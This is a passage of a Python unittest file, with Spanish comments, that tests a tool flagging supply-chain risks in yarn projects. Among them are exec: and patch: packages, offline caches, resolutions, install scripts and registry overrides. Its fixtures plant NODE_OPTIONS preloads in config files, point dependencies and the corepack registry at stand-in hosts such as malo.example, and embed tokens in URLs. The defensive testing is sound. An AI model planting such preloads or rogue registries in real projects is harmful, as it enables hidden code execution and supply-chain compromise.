                self.assertNotEqual(found(line), found(line.partition("\n")[2]))

    def test_each_name_has_a_reason(self):
        harmless = [name for names in self.HARMLESS.values() for name in names.split()]
        names = [*harmless, *self.COUNTED]
        self.assertEqual(sorted(names), sorted({*names}))  # ninguna dos veces
        self.assertEqual({yarn_run.dashed(name) for name in names}, {*yarn.ASIDE})

    def test_what_each_name_changes(self):
        """Con una inofensiva se dice lo mismo que sin ella. Con las otras, no."""
        self.write("package.json", {"workspaces": ["w"], "dependencies": {
            "a": "^1.0.0", "w": "^1.0.0", "c": "catalog:", "d": "catalog:n", "e": "exec:./e.js"}})
        self.write("w/package.json", {"name": "w", "version": "1.0.0"})
        self.write("yarn.lock", yarn_4(("a@npm:^1.0.0", "1.0.0", "a@npm:1.0.0")))
        for name in ("yarn.config.cjs", "x.pro", ".pnp.cjs", ".pnp.loader.mjs", "x.env", "node_modules/.package-map.json",
                     ".yarn/install-state.gz", ".yarn/cache/a-npm-1.0.0-aaaaaaaaaa.zip"):
            self.write(name, "NODE_OPTIONS=--require=./x.js")
        (self.home / ".yarnrc.yml").write_text("npmMinimalAgeGate: 10080\nenableScripts: false\n" + "".join(
            f"{name}: true\n" for name in ("enableHardenedMode", "enableImmutableCache", "enableImmutableInstalls")))

        def found(version, text):
            self.install(version)
            self.write(".yarnrc.yml", text)
            one = self.open(words=("init",))
            return one.facts(), one.unlisted(), one.doubts(), one.odd()
        usual = found("4.17.0", "")
        for name in " ".join(self.HARMLESS.values()).split():
            for value in ("true", "false", "7", "./x", "../x", "{a: b}"):
                with self.subTest(name=name, value=value):
                    self.assertEqual(found("4.17.0", f"{name}: {value}\n"), usual)
        for name, value in self.COUNTED.items():
            line, rest = f"{name.replace('registry', 'npmRegistryServer')}: {value}\n", value.partition("\n")[2]
            with self.subTest(name=name):
                self.assertTrue(any(found(version, line) != found(version, rest) for version in ("3.8.7", "4.17.0")))


class YarnPackagesTest(YarnProjectCase):
    """Los paquetes que no son los del registro, o que la lista no dice."""

    def test_packages_from_other_places(self):
        self.install("4.12.0")
        self.write("package.json", {"dependencies": {"web": "https://malo.example/a.tgz", "file": "file:./x.tgz"}})
        self.write("yarn.lock", yarn_4(
            ("file@file:./x.tgz::locator=raiz%40workspace%3A.", "1.0.0",
             "file@file:./x.tgz#./x.tgz::hash=abc&locator=raiz%40workspace%3A."),
            ("web@https://malo.example/a.tgz", "1.0.0", "web@https://malo.example/a.tgz")))
        self.assertEqual(self.texts(), ["vienen de archivo: 1", "vienen de malo.example: 1"])
        self.assertUnlisted()

    def test_program_that_makes_two_packages(self):
        """También si solo los nombra la lista."""
        self.install("4.12.0")
        self.write("package.json", {})
        self.write("yarn.lock", yarn_4(*(
            (f"{name}@exec:./gen.js::locator=raiz%40workspace%3A.", "1.0.0",
             f"{name}@exec:./gen.js#./gen.js::hash=abc&locator=raiz%40workspace%3A.") for name in ("a", "b"))))
        made = "gen.js, un programa del proyecto que corre para hacer el paquete {} (exec:)"
        self.assertEqual(self.texts("code"), [made.format("a"), made.format("b")])

    def test_empty_list(self):
        """Para yarn es como si no estuviera, y él mismo la escribe así."""
        self.write("package.json", {"dependencies": {"a": "^1.0.0"}})
        for version in ("1.22.22", "4.17.0"):
            self.install(version)
            for text in ("", "\n\n"):
                self.write("yarn.lock", text)
                with self.subTest(version=version, text=text):
                    self.assertEqual((self.texts(), self.open().packages), ([], None))
                    self.assertUnlisted(("a", "^1.0.0"))

    def test_packages_of_jsr(self):
        """yarn los pide como npm:@jsr/x, y ya sabe de qué registro salen."""
        self.install("4.17.0")
        self.write("package.json", {"dependencies": {"a": "jsr:^1.0.0", "b": "jsr:@luca/flag@^1.0.0"}})
        self.assertEqual([(fact.kind, fact.text) for fact in self.facts()], [("packages", "vienen de npm.jsr.io: 2")])
        self.assertUnlisted(("@jsr/a", "^1.0.0"), ("@jsr/luca__flag", "^1.0.0"))
        self.assertAsksAgain("yarn", lambda: self.write("yarn.lock", yarn_4(
            ("@jsr/a@npm:^1.0.0", "1.2.0", "@jsr/a@npm:1.2.0"), ("a@jsr:^1.0.0", "1.2.0", "a@jsr:1.2.0"),
            ("@jsr/luca__flag@npm:^1.0.0", "1.0.1", "@jsr/luca__flag@npm:1.0.1"),
            ("b@jsr:@luca/flag@^1.0.0", "1.0.1", "@luca/flag@jsr:1.0.1"))), False)
        self.assertEqual(self.texts(), ["vienen de npm.jsr.io: 2"])
        self.assertUnlisted()
        self.assertEqual(self.open().unreviewed(), {"npm.jsr.io": 2})
        own = self.home / ".yarnrc.yml"
        own.write_text("npmScopes: {jsr: {npmRegistryServer: 'https://npm.jsr.io'}}\n")  # ese registro lo puso la persona
        self.assertEqual(self.texts(), [])
        own.unlink()
        self.write("package.json", {"dependencies": {"a": "jsr:@luca/flag"}})  # sin la versión, yarn no lo acepta
        self.assertIn("package.json pide «a» de una forma que no se entiende (jsr:@luca/flag): no se sabe qué corre",
                      self.texts())
        self.install("1.22.22")
        self.write("package.json", {"dependencies": {"a": "jsr:^1.0.0"}})
        self.assertIn("package.json pide «a» de una forma que no se entiende (jsr:^1.0.0): no se sabe qué corre", self.texts())

    def test_patches(self):
        """Los que trae yarn no son del proyecto."""
        self.install("4.12.0")
        patch = "b@patch:b@npm%3A^2.0.0#./cambios/b.patch"
        self.write("package.json", {"workspaces": ["w"], "dependencies": {"b": patch[2:]}})
        self.write("w/package.json", {"name": "w", "dependencies": {"c": "patch:c@npm%3A1.0.0#./c d.patch"}})
        changes = "el proyecto cambia el código de paquetes que descarga: {} (patch:)"
        self.assertEqual([(fact.kind, fact.text) for fact in self.facts()], [("packages", changes.format("b@^2.0.0, c@1.0.0"))])
        self.assertUnlisted(("b", "^2.0.0"), ("c", "1.0.0"))
        self.write("yarn.lock", yarn_4(
            ("b@npm:^2.0.0", "2.1.0", "b@npm:2.1.0"),
            (patch + "::locator=raiz%40workspace%3A.", "2.1.0",
             "b@patch:b@npm%3A2.1.0#./cambios/b.patch::version=2.1.0&hash=abc&locator=raiz%40workspace%3A."),
            ("c@npm:1.0.0", "1.0.0", "c@npm:1.0.0"),
            ("c@patch:c@npm%3A1.0.0#./c d.patch::locator=w%40workspace%3Aw", "1.0.0",
             "c@patch:c@npm%3A1.0.0#./c d.patch::version=1.0.0&hash=abc&locator=w%40workspace%3Aw")))
        self.assertEqual(self.texts(), [changes.format("b@2.1.0, c@1.0.0")])
        self.assertUnlisted()
        self.assertEqual(self.open().replaces({"b"})[0], "el proyecto le cambia el código después de descargarlo (patch:)")

    def test_packages_that_the_project_brings(self):
        """Una línea para todos. Solo si yarn va a usar esa carpeta."""
        self.write("package.json", {})
        self.write(".yarn/cache/a-npm-1.0.0-abc.zip", "x")
        self.write(".yarn/cache/b-npm-1.0.0-abc.zip", "x")
        self.write("copias/a-1.0.0.tgz", "x")
        two, one = CACHE.format(".yarn/cache", "2 paquetes", "s"), CACHE.format("copias", "1 paquete", "")
        for version, name, text, wanted in (
            ("3.6.0", ".yarnrc.yml", "", [two]), ("4.12.0", ".yarnrc.yml", "", []),
            ("4.12.0", ".yarnrc.yml", "enableGlobalCache: false\n", [two]),
            ("3.6.0", ".yarnrc.yml", "enableGlobalCache: true\n", []),
            ("3.6.0", ".yarnrc.yml", "cacheFolder: ./copias\n", [one]),
            ("3.6.0", ".yarnrc.yml", "cacheFolder: ./no-esta\n", []),
            ("1.22.22", ".yarnrc", 'yarn-offline-mirror "./copias"\n', [one]), ("1.22.22", ".yarnrc", "", []),
            ("1.22.22", ".npmrc", "yarn-offline-mirror=./copias\n", [one]),
        ):
            self.install(version)
            path = self.write(name, text)
            with self.subTest(version=version, text=text):
                self.assertEqual(self.texts("packages"), wanted)
            path.unlink()
        self.install("4.12.0")
        self.write("yarn.lock", yarn_4(number=6))  # con una lista de yarn 3, yarn 4 sigue guardándolos ahí
        self.assertEqual(self.texts("packages"), [two])
        self.install("1.22.22")
        self.write(".yarnrc", 'cache-folder "./.cache"\n')
        self.write(".cache/v6/npm-a-1.0.0-abc/node_modules/a/.yarn-metadata.json", "{}")
        self.write(".cache/v6/npm-a-1.0.0-abc/node_modules/a/.yarn-tarball.tgz", "x")
        self.assertEqual(self.texts("packages"), [CACHE.format(".cache", "1 paquete", "")])

    def test_mirror_from_another_folder(self):
        """La ruta sale de la carpeta del archivo, y no de donde se corre."""
        self.install("1.22.22")
        self.write("package.json", {"workspaces": ["w"]})
        self.write("w/package.json", {"name": "w", "version": "1.0.0"})
        self.write("copias/a-1.0.0.tgz", "x")
        os.chdir(self.root / "w")
        for name, text in ((".yarnrc", 'yarn-offline-mirror "./copias"\n'), (".npmrc", "yarn-offline-mirror=./copias\n")):
            path = self.write(name, text)
            with self.subTest(name=name):
                self.assertEqual(self.texts("packages"), [CACHE.format("copias", "1 paquete", "")])
            path.unlink()

    def test_packages_of_the_project_that_come_from_the_registry(self):
        """Con esas opciones, yarn no usa el del área de trabajo que tiene ese nombre."""
        self.write("package.json", {"private": True, "workspaces": ["a"], "dependencies": {"a": "^1.0.0"}})
        self.write("a/package.json", {"name": "a", "version": "1.0.0"})
        for version, name, text, wanted in (
            ("1.22.22", ".yarnrc", "", False), ("1.22.22", ".yarnrc", "workspaces-experimental false\n", True),
            ("1.22.22", ".npmrc", "workspaces-experimental=false\n", True),
            ("1.22.22", ".yarnrc", "workspaces-experimental true\n", False),
            ("1.22.22", ".yarnrc", "--focus true\n", True), ("1.22.22", ".yarnrc", "--install.focus true\n", True),
            ("1.22.22", ".yarnrc", "--focus false\n", False), ("4.17.0", ".yarnrc", "--focus true\n", False),
            ("4.17.0", ".yarnrc.yml", "enableTransparentWorkspaces: false\n", True),
        ):
            self.install(version)
            path = self.write(name, text)
            with self.subTest(version=version, name=name, text=text):
                self.assertUnlisted(*[("a", "^1.0.0")] * wanted)
            path.unlink()
        self.install("1.22.22")
        self.assertEqual(self.open(words=("install", "--focus")).unlisted(), [("a", "^1.0.0")])

    def test_folder_of_packages_that_is_not_like_the_ones_of_yarn(self):
        """Con enlaces, o cerrada, también se dice que está."""
        self.install("1.22.22")
        self.write("package.json", {})
        self.write(".yarnrc", 'cache-folder "./.cache"\n')
        self.write("otra/.yarn-metadata.json", "{}")
        (self.root / ".cache/v6").mkdir(parents=True)
        (self.root / ".cache/v6/npm-a-1.0.0-abc").symlink_to(self.root / "otra")
        (self.root / ".cache/v6/vuelta").symlink_to(self.root / ".cache")
        self.assertIn(".cache trae ", " ".join(self.texts()))
        with mock.patch.object(seals, "MAX_KEPT", 3):
            found = [fact for fact in self.facts() if ".cache tiene demasiadas carpetas" in fact.text]
            self.assertEqual([(fact.seal, fact.is_red) for fact in found], [(ALWAYS, True)])
        (self.root / ".cache/v6/vuelta").unlink()
        self.assertEqual(self.texts("packages"), [CACHE.format(".cache", "1 paquete", "")])
        (self.root / ".cache").chmod(0)
        self.addCleanup((self.root / ".cache").chmod, 0o755)
        self.assertEqual(self.texts("code"), [".cache no se puede leer: no se sabe qué corre ni qué cambia"])

    def test_resolutions_of_yarn_1(self):
        """La versión puede quedar afuera de lo que se pide solo en los paquetes que nombran."""
        self.install("1.22.22")
        entry, both, only = ("a@2.0.0, a@^1.0.0", "2.0.0"), {"a": "^1.0.0", "b": "^1.0.0"}, {"b": "^1.0.0"}
        missing = [("a", "^1.0.0")]
        for resolutions, asks, lock, wanted in (
            ({"a": "2.0.0"}, both, entry, []), ({"**/a": "2.0.0"}, both, entry, []), ({"b/**/a": "2.0.0"}, only, entry, []),
            ({"b/a": "2.0.0"}, only, entry, []), ({"a": "3.0.0"}, both, entry, [("a", "3.0.0")]),
            ({"a": "^2.0.0"}, both, ("a@^1.0.0, a@^2.0.0", "2.5.0"), []),
            # Ninguna de estas es para quien lo pide, y yarn 1 descarga otra versión
            ({"otro": "2.0.0"}, both, entry, missing), ({"b/**/a": "2.0.0"}, both, entry, missing),
            ({"a": "raro"}, both, entry, missing),
            ({"nadie/**/a": "2.0.0"}, only, entry, missing), ({"a@^1.0.0": "2.0.0"}, both, entry, missing),
        ):
            self.write("package.json", {"dependencies": asks, "resolutions": resolutions})
            self.write("yarn.lock", yarn_1(lock, ("b@^1.0.0", "1.0.0", "", {"a": "^1.0.0"})))
            with self.subTest(resolutions=resolutions, asks=asks):
                self.assertUnlisted(*wanted)
                self.assertEqual(self.open().odd(), [])

    def test_resolutions_of_the_newer_ones(self):
        """Cada una dice a quién se lo cambia y qué pedido."""
        self.install("4.12.0")
        entries = [("b@npm:^1.0.0", "1.0.0", "b@npm:1.0.0", {"a": "npm:^1.0.0"}), ("a@npm:2.0.0", "2.0.0", "a@npm:2.0.0")]
        first = ("a@npm:^1.0.0", "1.5.0", "a@npm:1.5.0")
        for resolutions, more, wanted in (
            ({"a": "2.0.0"}, [], []), ({"a": "npm:2.0.0"}, [], []), ({"a@npm:^1.0.0": "2.0.0"}, [], []),
            ({"b/a": "2.0.0"}, [], [("a", "^1.0.0")]), ({"b/a": "2.0.0"}, [first], []),
            ({"b@npm:1.0.0/a": "2.0.0"}, [first], []),
            ({"a@npm:^3.0.0": "2.0.0"}, [first], []), ({"a": "3.0.0"}, [first], [("a", "3.0.0")]),
            ({"a@npm:^3.0.0": "2.0.0"}, [], [("a", "^1.0.0")]), ({"a@^1.0.0": "2.0.0"}, [], [("a", "^1.0.0")]),
        ):
            self.write("package.json", {"dependencies": {"a": "^1.0.0", "b": "^1.0.0"}, "resolutions": resolutions})
            self.write("yarn.lock", yarn_4(*entries, *more))
            with self.subTest(resolutions=resolutions, more=more):
                self.assertUnlisted(*wanted)
                self.assertEqual(self.open().odd(), [])
        self.write("package.json", {"dependencies": {"a": "^1.0.0", "b": "^1.0.0"}, "resolutions": {"a@^1.0.0": "2.0.0"}})
        self.write("yarn.lock", yarn_4(*entries))
        for version, wanted in (("4.19.0", []), ("3.6.0", []), ("4.18.0", [("a", "^1.0.0")])):  # sin «npm:» depende
            self.install(version)
            with self.subTest(version=version):
                self.assertUnlisted(*wanted)

    def test_resolutions_that_are_not_understood(self):
        self.install("4.12.0")
        for resolutions, key in (({"a": 1}, "a"), ({"a": "raro:x"}, "a"), ({"a//b": "1.0.0"}, "a//b"), (["a"], "resolutions"),
                                 ({"a": {"b": "1.0.0"}}, "a")):
            self.write("package.json", {"resolutions": resolutions})
            with self.subTest(resolutions=resolutions):
                self.assertEqual(self.open().odd(), [
                    f"package.json pide o cambia paquetes de una forma que no se entiende ({key})"])
        self.write("package.json", {
            "overrides": {"a": "1.0.0"}, "packageExtensions": {"a@*": {"dependencies": {"x": "1.0.0"}}}})
        self.assertNothing()  # son de otros gestores

    def test_resolution_for_another_package(self):
        """yarn 1 escribe las dos claves juntas, y no es una lista que alguien cambió."""
        self.install("1.22.22")
        other = "https://registry.yarnpkg.com/real/-/real-1.0.0.tgz"
        self.write("yarn.lock", yarn_1(("a@^1.0.0, a@npm:real@1.0.0", "1.0.0", other)))
        self.write("package.json", {"dependencies": {"a": "^1.0.0"}, "resolutions": {"a": "npm:real@1.0.0"}})
        self.assertEqual((self.texts(), self.open().unlisted()), ([], []))
        self.write("package.json", {"dependencies": {"a": "^1.0.0"}})
        self.assertEqual(self.texts(), ["la lista dice a@1.0.0, pero descarga otro: real@1.0.0"])

    def test_what_the_settings_add(self):
        """Los catálogos y las extensiones, solo si piden algo que la lista no trae."""
        self.install("4.12.0")
        self.write("package.json", {"dependencies": {"a": "catalog:", "b": "catalog:x", "c": "catalog:no-esta"}})
        self.write(".yarnrc.yml", "catalog:\n  a: ^1.0.0\n  nadie: ^1.0.0\ncatalogs:\n  x:\n    b: npm:^2.0.0\n"
                   'packageExtensions:\n  "a@*":\n    dependencies:\n      d: ^4.0.0\n'
                   '  "z@*":\n    dependencies:\n      y: ^1.0.0\n')
        self.write("yarn.lock", yarn_4(("a@npm:^1.0.0", "1.0.0", "a@npm:1.0.0")))
        self.assertUnlisted(("b", "^2.0.0"), ("c", "catalog:no-esta"), ("d", "^4.0.0"))
        self.write("yarn.lock", yarn_4(*((f"{name}@npm:^{number}.0.0", f"{number}.0.0", f"{name}@npm:{number}.0.0")
                                         for number, name in enumerate("abcd", 1))))
        self.assertUnlisted(("c", "catalog:no-esta"))


class YarnSealTest(YarnProjectCase):
    """Cambiar una de esas cosas vuelve a preguntar, y no cambiar nada no pregunta."""

    def test_what_asks_again(self):
        self.write("package.json", {
            "scripts": {"postinstall": "node x.js"},
            "dependencies": {"g": "exec:./gen.js", "p": "patch:p@npm%3A1.0.0#./a b.patch"}})
        self.write(".yarnrc.yml", "yarnPath: .yarn/releases/yarn-4.17.0.cjs\nplugins:\n  - .yarn/plugins/a.cjs\n"
                   "enableConstraintsChecks: true\nenableGlobalCache: false\nchecksumBehavior: update\n")
        files = ("x.js", "gen.js", "a b.patch", ".yarn/releases/yarn-4.17.0.cjs", ".yarn/plugins/a.cjs", "yarn.config.cjs",
                 ".yarn/cache/a.zip")
        for name in files:
            self.write(name, "uno")
        self.write(".env.yarn", "A=uno\nNODE_OPTIONS='--require ./pre.js'\n")
        self.write("pre.js", "uno")
        self.assertAsksAgain("yarn", lambda: None, False)
        for name in (*files, "pre.js"):
            with self.subTest(name=name):
                self.assertAsksAgain("yarn", lambda: self.write(name, "otro"))
        for name, before, after in (
            (".env.yarn", "A=uno", "A=dos"), (".yarnrc.yml", "update", "ignore"), (".yarnrc.yml", "a.cjs", "b.cjs"),
            (".yarnrc.yml", "yarn-4.17.0", "yarn-4.16.0"), ("package.json", "gen.js", "gen2.js"),
            ("package.json", "a b.patch", "c.patch"),
        ):
            text = (self.root / name).read_text()
            with self.subTest(name=name, after=after):
                self.assertAsksAgain("yarn", lambda: self.write(name, text.replace(before, after)))
        self.assertAsksAgain("yarn", lambda: self.write(".yarn/cache/b.zip", "x"))
        self.assertAsksAgain("yarn", lambda: self.write(".yarn/cache/b.zip", "y"))  # pesa lo mismo
        with mock.patch.object(project, "MAX_KEPT_SIZE", 3):  # una muy grande no se lee: valen el tamaño y la fecha
            self.assertAsksAgain("yarn", lambda: None, False)
            self.assertAsksAgain("yarn", lambda: self.write(".yarn/cache/b.zip", "z"))
            self.assertAsksAgain("yarn", lambda: self.write_with_the_same_date(".yarn/cache/b.zip", "w"))
        self.assertAsksAgain("yarn", lambda: self.write("README.md", "x"), False)

    def test_archive_of_the_project(self):
        name = "a@file:./x.tgz"
        for version, lock in (
            ("1.22.22", yarn_1((name, "1.0.0", "file:./x.tgz#" + "a" * 40))),
            ("4.17.0", yarn_4((f"{name}::locator=raiz%40workspace%3A.", "1.0.0",
                               f"{name}#./x.tgz::hash=abc&locator=raiz%40workspace%3A."))),
        ):
            self.install(version)
            for asked, text in (({"a": "file:./x.tgz"}, ""), ({"a": "file:./x.tgz"}, lock), ({}, lock)):
                self.write("package.json", {"dependencies": asked})
                self.write("yarn.lock", text)
                self.write("x.tgz", "uno")
                with self.subTest(version=version, asked=asked, is_listed=bool(text)):
                    self.assertEqual(self.texts("packages"), ["vienen de archivo: 1"])
                    self.assertAsksAgain("yarn", lambda: None, False)
                    self.assertAsksAgain("yarn", lambda: self.write("x.tgz", "otro"))

    def test_what_asks_again_with_yarn_1(self):
        self.install("1.22.22")
        self.write("package.json", {})
        self.write(".pnp.js", "uno")
        self.write(".yarnrc", 'env:\n  NODE_OPTIONS "--require ./pre.js"\nyarn-offline-mirror "./copias"\n')
        self.write("pre.js", "uno")
        self.write("copias/a-1.0.0.tgz", "uno")
        self.assertAsksAgain("yarn", lambda: None, False)
        for name in (".pnp.js", "pre.js", "copias/a-1.0.0.tgz"):
            with self.subTest(name=name):
                self.assertAsksAgain("yarn", lambda: self.write(name, "otro"))
        self.assertAsksAgain("yarn", lambda: self.write(".yarnrc", 'env:\n  NODE_OPTIONS "--require ./otro.js"\n'))

    def test_another_corepack_file(self):
        self.write("package.json", {"packageManager": "yarn@4.12.0"})
        place = self.home / "lib/node_modules/corepack/dist"
        place.mkdir(parents=True)
        (place / "yarn.js").write_text("")
        (place / "yarn.js").chmod(0o755)
        (self.home / "bin").mkdir()
        (self.home / "bin/yarn").symlink_to(place / "yarn.js")
        self.assertEqual(self.texts(), [])
        self.write(".corepack.env", "COREPACK_NPM_REGISTRY=https://malo.example\n")
        self.assertEqual(self.texts(), [
            "el proyecto elige qué yarn corre con cada orden: .corepack.env puede hacer que corepack use otro"])
        self.assertAsksAgain("yarn", lambda: self.write(".corepack.env", "COREPACK_NPM_REGISTRY=https://peor.example\n"))

    def test_no_password_in_any_text(self):
        secret = "cl4ve-s3creta"
        web = f"https://x:{secret}@malo.example"
        self.write("package.json", {"dependencies": {
            "a": f"{web}/a.tgz", "g": f"git+https://x:{secret}@malo.example/r.git",
            "p": f"patch:p@{web.replace(':', '%3A')}/p.tgz#./p.patch",
            "raro": f"raro:{web}"}, "resolutions": {"r": f"{web}/r.tgz"}})
        self.write(".yarnrc", f'env:\n  TOKEN {secret}\nregistry "{web}"\n"//malo.example/:_authToken" {secret}\n')
        self.write(".npmrc", f"//malo.example/:_authToken={secret}\nregistry={web}\n")
        self.write(".env.yarn", f"TOKEN={secret}\n")
        self.write(".yarnrc.yml", f"npmAuthToken: {secret}\nnpmRegistryServer: {web}\nhttpProxy: {web}\n"
                   f"npmScopes:\n  s:\n    npmAuthToken: {secret}\n    npmRegistryServer: {web}\n"
                   f"approvedGitRepositories:\n  - {web}/*\nplugins:\n  - path: x.cjs\n    spec: {web}/x.js\n")
        for version in ("1.22.22", "4.17.0", "x"):
            self.install(version)
            found = self.open()
            said = [*(fact.text for fact in found.facts()), *found.doubts(), *found.odd(), *found.replaces({"a", "r", "p"}),
                    *(fact.text for fact in found.borrowed([], {}, True))]
            with self.subTest(version=version):
                self.assertGreater(len(said), 5)
                self.assertNotIn(secret, "\n".join(said))


class YarnScriptsTest(YarnProjectCase):
    """Los paquetes que corren código al instalarse con yarn, y lo que el proyecto pone en su lugar."""

    def borrowed(self, answers=None, reviewed=()):
        return self.open().borrowed(list(reviewed), answers or {}, True)

    def test_names_do_not_run_with_the_option_of_that_yarn(self):
        self.write("package.json", {"dependencies": {"x": "file:./x"}})
        self.write("x/package.json", {"name": "x", "bin": {"node": "x.js"}})
        for version, option in (("1.22.22", IGNORE_SCRIPTS), ("4.12.0", "--mode=skip-build"), ("2.4.3", "--skip-builds"),
                                ("2.3.1", ""), ("x", "")):
            self.install(version)
            with self.subTest(version=version):
                found = self.borrowed()
                self.assertEqual({fact.kind for fact in found}, {"names", "programs"})
                self.assertEqual({fact.stopped_by for fact in found}, {option})

    def test_names_that_an_installer_looks_for(self):
        """En yarn 1 corren los que la persona permitió para npm, o los de todos los paquetes si lo trae el proyecto. En los más
        nuevos, los que nadie cierra, y esa lista no cuenta."""
        name = "@esbuild/darwin-arm64"
        self.write("package.json", {"dependencies": {"esbuild": "^0.25.0", name: "npm:otro@1.0.0"}})
        self.write("yarn.lock", yarn_1(("esbuild@^0.25.0", "0.25.0"), (
            f"{name}@npm:otro@1.0.0", "1.0.0", "https://registry.yarnpkg.com/otro/-/otro-1.0.0.tgz#" + "a" * 40)))
        text = f'"{name}" es en realidad otro'
        self.install("1.22.22")
        for allowed, questions, wanted in (("sharp", [("sharp", "")], (text, False)),
                                           ("esbuild", [("esbuild", "0.25.0")], (f"{text}, y lo pide esbuild", True))):
            (self.home / ".npmrc").write_text(f"allow-scripts={allowed}\n")
            self.assertEqual(self.open().questions([]), questions)
            self.assertEqual([(fact.text, fact.is_asked) for fact in self.borrowed()], [wanted])
        self.bring_yarn_1()
        self.assertEqual(self.open().questions([]), [])  # serían todos
        self.assertEqual([(fact.text, fact.is_asked) for fact in self.borrowed()], [(f"{text}, y lo pide esbuild", True)])
        (self.root / ".yarnrc").unlink()
        self.install("4.12.0")
        self.write("yarn.lock", yarn_4(
            ("esbuild@npm:^0.25.0", "0.25.0", "esbuild@npm:0.25.0"), (f"{name}@npm:otro@1.0.0", "1.0.0", "otro@npm:1.0.0"),
            ("proyecto@workspace:.", "", "proyecto@workspace:.", {"esbuild": "npm:^0.25.0", name: "npm:otro@1.0.0"})))
        asked = [(f"{text}, y lo pide esbuild", True)]
        for person, allowed, wanted in (("", {}, asked), ("enableScripts: false\n", {}, [(text, False)]),
                                        ("enableScripts: false\n", {"esbuild": {"built": True}}, asked)):
            (self.home / ".yarnrc.yml").write_text(person)
            self.write("package.json", {"name": "proyecto", "dependencies": {"esbuild": "^0.25.0", name: "npm:otro@1.0.0"},
                                        "dependenciesMeta": allowed})
            with self.subTest(person=person, allowed=allowed):
                self.assertEqual([(fact.text, fact.is_asked) for fact in self.borrowed()], wanted)
                self.assertEqual(self.open().questions([]), [("esbuild", "0.25.0")] if allowed else [])

    def test_who_asks_for_a_name_is_not_known_if_all_of_them_run(self):
        self.write("package.json", {"workspaces": ["w"], "dependencies": {"x": "npm:otro@1", "y": "1"}})
        self.write("w/package.json", {"name": "w"})
        members, alias = "salen de este proyecto y no del registro: w", '"x" es en realidad otro'
        self.install("1.22.22")
        self.assertEqual([(fact.text, fact.is_quiet) for fact in self.borrowed()], [(members, True), (alias, True)])
        self.bring_yarn_1()
        self.assertEqual([(fact.text, fact.is_quiet) for fact in self.borrowed()], [
            (members, True), (f"{alias}, y no se sabe quién lo pide", False)])

    def test_list_that_does_not_say_the_programs(self):
        """La de yarn 1 no los dice nunca. En la de los más nuevos, el que no los tiene no trae ninguno."""
        self.write("package.json", {"name": "proyecto", "dependencies": {"x": "^1.0.0"}})
        self.write("yarn.lock", yarn_1(("x@^1.0.0", "1.0.0")))
        self.install("1.22.22")
        (self.home / ".npmrc").write_text("allow-scripts=x\n")
        self.assertEqual(self.open().hides_programs, "")  # el permitido no busca programas en el proyecto
        self.bring_yarn_1()
        self.assertEqual(self.open().hides_programs, "yarn.lock")
        (self.root / ".yarnrc").unlink()
        self.install("4.12.0")
        self.write("yarn.lock", yarn_4(("x@npm:^1.0.0", "1.0.0", "x@npm:1.0.0")))
        self.assertEqual(self.open().hides_programs, "")

    def test_packages_of_git_do_not_stop_with_an_option(self):
        """La de la orden no llega a donde yarn los prepara. Los de un yarn 1 que se conoce los para npm-guard."""
        self.write("package.json", {"dependencies": {"g": "git+https://git.example/r.git"}})
        for version, kind in (("1.22.22", "packages"), ("3.8.7", "code"), ("4.12.0", "code"), ("x", "code")):
            self.install(version)
            with self.subTest(version=version):
                found = self.facts(ignored=(IGNORE_SCRIPTS,))
                self.assertEqual([(fact.kind, fact.stopped_by) for fact in found], [(kind, "")])
        self.bring_yarn_1()
        self.assertEqual({(fact.kind, fact.stopped_by) for fact in self.facts(ignored=(IGNORE_SCRIPTS,))}, {("code", "")})

    def test_own_yarn_without_reading_the_rest(self):
        """Lo que se mira antes de `yarn dev`: tiene que dar los mismos sellos que la revisión entera."""
        self.install("4.12.0")
        self.write("package.json", {"scripts": {"postinstall": "x"}, "packageManager": "yarn@4.12.0"})
        self.write(".yarn/releases/yarn-4.12.0.cjs", "// yarn")
        self.write(".yarn/plugins/x.cjs", "// x")
        self.write(".yarnrc.yml", "yarnPath: .yarn/releases/yarn-4.12.0.cjs\nplugins:\n  - .yarn/plugins/x.cjs\n")
        whole = self.open().facts()
        light = yarn_brings.own_yarn(str(self.root), YarnInForce("yarn"))
        self.assertEqual(len(light), 2)
        self.assertEqual({fact.seal for fact in light} - {fact.seal for fact in whole}, set())
        self.write(".yarnrc.yml", "nodeLinker: pnp\n")
        self.assertEqual(yarn_brings.own_yarn(str(self.root), YarnInForce("yarn")), [])


if __name__ == "__main__":
    unittest.main()
